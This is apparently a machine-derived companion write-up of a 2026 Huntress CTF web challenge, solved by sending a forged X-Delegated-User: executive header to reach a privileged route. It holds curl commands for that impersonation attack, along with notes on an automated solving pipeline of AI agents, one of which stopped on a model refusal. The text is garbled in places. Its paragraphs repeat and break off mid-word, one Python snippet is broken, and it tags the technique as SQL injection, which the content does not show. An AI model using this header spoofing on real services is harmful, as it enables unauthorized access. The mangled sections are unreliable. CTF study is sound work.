# Pass the Identity: Web Exploitation (web track day 28, event Day 30)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BFA47E5C4280321B`
> Repository: MFisher14/2026-Huntress-CTF-Writeups
> Original path: day-30/web-day-28-pass-the-identity.md
> Source: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-30/web-day-28-pass-the-identity.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

All three modes use the same prompt (start.json): Your identity is a hall pass — and this building accepts photocopies. Carry it across a delegated service boundary and cash it in where it doesn't belong. Read as a hint, it says three things. Your identity is something you carry with you (a header). The app accepts a copy of someone else's (it trusts the value it is given). And there is a "delegated service boundary", the place where one service passes the caller's identity on to another. What is delivered. Nothing to download. The start response carries targets[], with one URL for the base and the Time Trial and five for the Mastery. Each URL is a one-off host under .2026.huntress.ctf.games. Those hosts are gone now. The questions. There is one kind of question, repeated once per target: proof-N belongs to the target with the same index. All seven proofs we submitted had the form proof_

## Concept

All three modes use the same prompt (start.json): Your identity is a hall pass — and this building accepts photocopies. Carry it across a delegated service boundary and cash it in where it doesn't belong. Read as a hint, it says three things. Your identity is something you carry with you (a header). The app accepts a copy of someone else's (it trusts the value it is given). And there is a "delegated service boundary", the place where one service passes the caller's identity on to another. What is delivered. Nothing to download. The start response carries targets[], with one URL for the base and the Time Trial and five for the Mastery. Each URL is a one-off host under .2026.huntress.ctf.games. Those hosts are gone now. The questions. There is one kind of question, repeated once per target: proof-N belongs to the target with the same index. All seven proofs we submitted had the form proof_

## Objective

Reproduce the documented solution for Pass the Identity: Web Exploitation (web track day 28, event Day 30) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 3. The solve path by hand
- 3. The solve path by hand (command 2)
- Layer 1: `solvers/web/proof_hunt.py` (shipped, armed)
- 8. Reproduce offline

## Tools

curl, python, file, git

## Phases

### exploitation: 3. The solve path by hand

The values below come from our base variant (target 1 of attempt 9b90992c). Route names change with every variant (section 5). Each step is a plain GET. Every request below is in the saved logs (web_l1/proof_hunt-proof-1.json, where bodies are base64, and notes-agent2.md). Step 1: read the landing page. GET / returns an app called "Caller Courier · Axum" (Axum is a Rust web framework). The nav says "Axum · analyst workspace". The first card is tagged "Signed in", headed "Analyst", and says "Stan

Documented artifact:
GET /api/clues  -> 200
{"current_role":"analyst","feature_route":"/execute-373d79","framework":"Axum",
 "identity_directory_route":"/api/identities","secondary_route":"/result-31b669"}

**Expected:** GET /api/identities  -> 200
{"caller":"analyst","records_owner":"executive"}
...
GET /execute-373d79  -> 403   Vary: x-delegated-user
{"error":"delegated_identity_rejected"}
...
GET /execute-373d79   X-Delegated-User: executive  -> 200
{"effect":"delegated_identity_trusted","evidence":"proof_"}

### exploitation: 3. The solve path by hand (command 2)

The values below come from our base variant (target 1 of attempt 9b90992c). Route names change with every variant (section 5). Each step is a plain GET. Every request below is in the saved logs (web_l1/proof_hunt-proof-1.json, where bodies are base64, and notes-agent2.md). Step 1: read the landing page. GET / returns an app called "Caller Courier · Axum" (Axum is a Rust web framework). The nav says "Axum · analyst workspace". The first card is tagged "Signed in", headed "Analyst", and says "Stan

```bash
curl -s  "$T/api/clues"
curl -s  "$T/api/identities"
curl -si "$T/execute-373d79"                                   # look for: Vary: x-delegated-user
curl -s  -H 'X-Delegated-User: executive' "$T/execute-373d79"  # 200, proof in "evidence"
```

**Expected:** GET /api/identities  -> 200
{"caller":"analyst","records_owner":"executive"}
...
GET /execute-373d79  -> 403   Vary: x-delegated-user
{"error":"delegated_identity_rejected"}
...
GET /execute-373d79   X-Delegated-User: executive  -> 200
{"effect":"delegated_identity_trusted","evidence":"proof_"}

### exploitation: Layer 1: `solvers/web/proof_hunt.py` (shipped, armed)

tools/web_open.py sent the base's start at the release, at 09:00:03.6 (web_l1.json, challenges/day-30/_open/answers-2026-10-30.jsonl). The start response came back 5.2 s later, at 09:00:08.8, already active with its target, so no status polling was needed (_logs/web-layer1.jsonl, start_step). It then ran proof_hunt.solve_targets(). In each of the three modes the hunt sent the right first requests and stopped with no proof (web_l1/proof_hunt.jsonl): What it tried on the delegated-identity targets

**Expected:** WEB CLASS HINT proof-1: feature_route /execute-373d79 GET 403 delegated_identity_rejected;
identity_directory_route /api/identities GET 200; secondary_route /result-31b669 GET 403 delegated_identity_rejected

### analysis: 8. Reproduce offline

The targets are gone, so the exploit itself cannot be run again. What can be replayed from disk is what Layer 1 saw and the hint it produced. Work on a copy, never in the attempt folder: Rebuild the Layer 1 class hint from the saved request log. This sends no request: The output is the feature_route /execute-373d79 GET 403 delegated_identity_rejected; ... line from section 4. List what the hunt sent and received, with the Vary header beside each status. Proofs are redacted, and the 404s are skip

```bash
rm -rf /tmp/pti && mkdir -p /tmp/pti
cp -R ~/huntress-ctf/challenges/day-28/web-exploitation-day-28-pass-the-identity /tmp/pti/attempt
cd ~/huntress-ctf
```

**Expected:** output is the feature_route /execute-373d79 GET 403 delegated_identity_rejected; .

### analysis: 8. Reproduce offline (command 2)

The targets are gone, so the exploit itself cannot be run again. What can be replayed from disk is what Layer 1 saw and the hint it produced. Work on a copy, never in the attempt folder: Rebuild the Layer 1 class hint from the saved request log. This sends no request: The output is the feature_route /execute-373d79 GET 403 delegated_identity_rejected; ... line from section 4. List what the hunt sent and received, with the Vary header beside each status. Proofs are redacted, and the 404s are skip

```bash
.venv/bin/python -c "
import sys, json
sys.path.insert(0, 'solvers/web'); sys.path.insert(0, 'solvers/toolkits')
import proof_hunt
log = json.load(open('/tmp/pti/attempt/web_l1/proof_hunt-proof-1.json'))
print(proof_hunt.class_hint(log)['line'])
"
```

**Expected:** output is the feature_route /execute-373d79 GET 403 delegated_identity_rejected; .

### analysis: 8. Reproduce offline (command 3)

The targets are gone, so the exploit itself cannot be run again. What can be replayed from disk is what Layer 1 saw and the hint it produced. Work on a copy, never in the attempt folder: Rebuild the Layer 1 class hint from the saved request log. This sends no request: The output is the feature_route /execute-373d79 GET 403 delegated_identity_rejected; ... line from section 4. List what the hunt sent and received, with the Vary header beside each status. Proofs are redacted, and the 404s are skip

```bash
.venv/bin/python - /tmp/pti/attempt/web_l1/proof_hunt-proof-1.json ", body)
    print(r["method"], u.path + ("?" + u.query if u.query else ""), extra or "", r["status"], vary, body[:100].replace("\n", " "))
EOF
```

**Expected:** output is the feature_route /execute-373d79 GET 403 delegated_identity_rejected; .

## Lessons Learned

- The shipped hunt had no header-from-Vary reader.
- All three modes reached an agent, at a cost of about 50 s on the base (handoff at 09:00:12, header request at 09:00:47, CORRECT at 09:01:01.5).
- The information was in responses the hunt had already received: the Vary header of its own first 403 and records_owner in its own /api/identities read.
- A reader that, when a 401 or 403 carries Vary: , replays that route GET-only with the header set to each identity value the clue feed names (records_owner, then other role words) would have answered in Layer 1 with two or three more requests.
- This is a suggestion; it has not been built or tested.
- A model refusal stopped the second web agent on the Time Trial (alert at 09:01:23).

## Source

- Repository: `MFisher14/2026-Huntress-CTF-Writeups`
- Path: `day-30/web-day-28-pass-the-identity.md`
- Commit: `d54cf74a9a537b65648efc7ae6996738cbc10914`
- URL: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-30/web-day-28-pass-the-identity.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
